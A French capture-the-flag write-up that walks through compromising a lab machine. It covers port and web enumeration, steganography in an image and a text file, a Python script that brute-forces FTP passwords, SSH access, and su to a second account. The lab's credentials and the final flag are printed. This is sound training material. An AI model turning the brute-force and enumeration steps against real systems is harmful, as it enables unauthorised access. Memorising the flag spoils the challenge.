# Musa Troglodytarum

## Techniques used
L'objectif de ce challenge était de récupérer le flag `user.txt`.

Tout d'abord, j'ai commencé par un scan nmap pour voir quels services étaient ouverts :
```bash
nmap -sV -p- 10.10.0.41
```
J'ai vu qu'il y avait trois ports ouverts : le port 21 pour du FTP, le port 22 pour du SSH et le port 80 pour un serveur web Apache. J'ai d'abord essayé de me connecter en anonymous sur le FTP mais l'accès a été refusé, je me suis donc concentré sur le site web.

J'ai utilisé `gobuster` pour chercher des dossiers sur le site web et j'ai repéré un dossier `/assets/`. En allant inspecter le fichier `/assets/style.css`, j'ai trouvé un commentaire laissé dans le code qui donnait un lien vers une page cachée : `/l3_B4n4N13r_D3s_M0nT4gN3s.php`. 
En faisant une requête curl dessus, j'ai vu que la page faisait une redirection vers un dossier secret contenant une image `Hot_Babe.png`.

J'ai inspecté cette image et j'ai vu que des données étaient cachées tout à la fin du fichier (après la fin normale du PNG). En extrayant ces données avec un petit script Python, j'ai trouvé un message qui donnait le nom d'utilisateur FTP (`banane_celeste`) ainsi qu'une liste de 200 mots de passe possibles.

Comme le serveur FTP bloquait quand j'essayais de brute-force trop vite avec Hydra, j'ai fait un script Python avec `ftplib` pour tester les mots de passe un par un. Le bon mot de passe était `gPKTq8qo+MzagarcIxgO`.

Une fois connecté sur le FTP, j'ai récupéré un fichier nommé `Valerian's_Creds.txt`. En l'ouvrant, j'ai remarqué que du texte était caché sous forme de stéganographie avec des espaces et des tabulations à la fin des lignes. J'ai écrit un script Python pour convertir ces espaces et tabulations en binaire puis en texte ASCII, ce qui m'a donné les accès SSH de `valerian` (`T4k_t4k_S0lide_Dyn0_int0_Cr1mP`).

Je me suis connecté en SSH sur le compte de valerian. Dans le message de bienvenue, il était écrit de chercher une cachette secrète. Avec la commande `find`, j'ai trouvé un fichier caché dans `/usr/games/s3cr3t/.msg_fr0m_v4l3r14n`. Ce fichier était un message destiné à son collègue `gabriel` qui donnait son mot de passe en clair : `ca_serait_jamais_arrive_en_haskell`.

Je suis passé sur le compte de gabriel avec la commande `su - gabriel` et j'ai enfin pu lire le fichier `user.txt` dans son dossier pour récupérer le flag :
```text
EPI{l3_7R0nC_3S7_3N_R34Li73_un_PS3ud0_7r0NC_InCR0ya8Le}
```

-----

## Tools used
J'ai utilisé nmap pour scanner les ports de la machine, gobuster et curl pour l'énumération du site web et suivre les redirections, Python pour extraire les données cachées dans l'image et décoder le texte en espaces/tabulations, la librairie ftplib de Python pour tester les mots de passe sur le FTP sans le faire crasher, et enfin ssh et su pour me connecter et changer d'utilisateur.

-----

## Commands typed and their output

### Commande 1 : Scan nmap
```bash
nmap -sV -p- 10.10.0.41
```
Cette commande permet de scanner tous les ports ouverts sur la machine.
```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd
22/tcp open  ssh     OpenSSH
80/tcp open  http    Apache httpd
```

### Commande 2 : Lecture du fichier CSS
```bash
curl -s http://10.10.0.41/assets/style.css
```
Cette commande permet de lire le fichier CSS pour y trouver le commentaire caché.
```text
  /* Nice to see someone checking the stylesheets.
     Take a look at the page: /l3_B4n4N13r_D3s_M0nT4gN3s.php
  */
```

### Commande 3 : Suivi de la redirection de la page secrète
```bash
curl -i http://10.10.0.41/l3_B4n4N13r_D3s_M0nT4gN3s.php
```
Cette commande permet d'analyser les en-têtes HTTP et de voir vers quel dossier caché on est redirigé.
```text
HTTP/1.1 302 Found
Location: intermediary.php?hidden_directory=/L3s_Fru1ts_s0nt_c0NNus_Gen3raL3m3nt_s0Us_l3_N0m_D3_B4N4n3
```

### Commande 4 : Extraction du texte caché dans l'image
```bash
python3 -c "
data = open('Hot_Babe.png', 'rb').read()
idx = data.find(b'IEND')
print(data[idx+8:idx+250].decode('latin-1'))
"
```
Cette commande extrait le texte situé après la fin du fichier image (après le marqueur IEND).
```text
Eh, you've earned this. Username for FTP is banane_celeste
One of these is the password:
iVBORw0KGgoAAAANSUhE
...
```

### Commande 5 : Brute-force lent du FTP en Python
```bash
python3 -c "
import ftplib
host, user = '10.10.0.41', 'banane_celeste'
with open('passlist.txt') as f:
    passwords = [l.strip() for l in f if l.strip()]
for pwd in passwords:
    try:
        ftp = ftplib.FTP(host, timeout=3)
        ftp.login(user, pwd)
        print(f'[+] Valide : {pwd}')
        ftp.retrlines('LIST')
        ftp.quit()
        break
    except ftplib.error_perm:
        pass
"
```
Cette commande teste les mots de passe un par un pour ne pas surcharger le serveur FTP.
```text
[+] Valide : gPKTq8qo+MzagarcIxgO
-rw-r--r--    1 1002     1002         1073 Jul 23 13:42 Valerian's_Creds.txt
```

### Commande 6 : Décodage des espaces et tabulations (Whitespace)
```bash
python3 -c "
with open('Valerian\'s_Creds.txt', 'rb') as f:
    lines = f.readlines()
decoded = []
for l in lines:
    st = ''.join(['0' if b == 32 else ('1' if b == 9 else '') for b in l])
    if len(st) >= 8:
        decoded.append(chr(int(st[-8:], 2)))
print(''.join(decoded))
"
```
Cette commande transforme les espaces (0) et tabulations (1) cachés dans le fichier pour révéler les identifiants SSH.
```text
User: valerian
Password: T4k_t4k_S0lide_Dyn0_int0_Cr1mP
```

### Commande 7 : Recherche de la cachette secrète
```bash
find / -iname "*s3cr3t*" 2>/dev/null
cat /usr/games/s3cr3t/.msg_fr0m_v4l3r14n
```
Ces commandes permettent de trouver le message caché sur la machine après s'être connecté en SSH.
```text
Yo gab,
Careful about your password, IT said that it isn't secured enough!
Honestly I think that "ca_serait_jamais_arrive_en_haskell" is fine, but whatever, just letting you know!

Solidement votre,
   -Valerian
```

### Commande 8 : Changement d'utilisateur et affichage du flag
```bash
su - gabriel
cat user.txt
```
Cette commande permet de se connecter en tant que gabriel avec son mot de passe et de lire le flag user.txt.
```text
EPI{l3_7R0nC_3S7_3N_R34Li73_un_PS3ud0_7r0NC_InCR0ya8Le}
```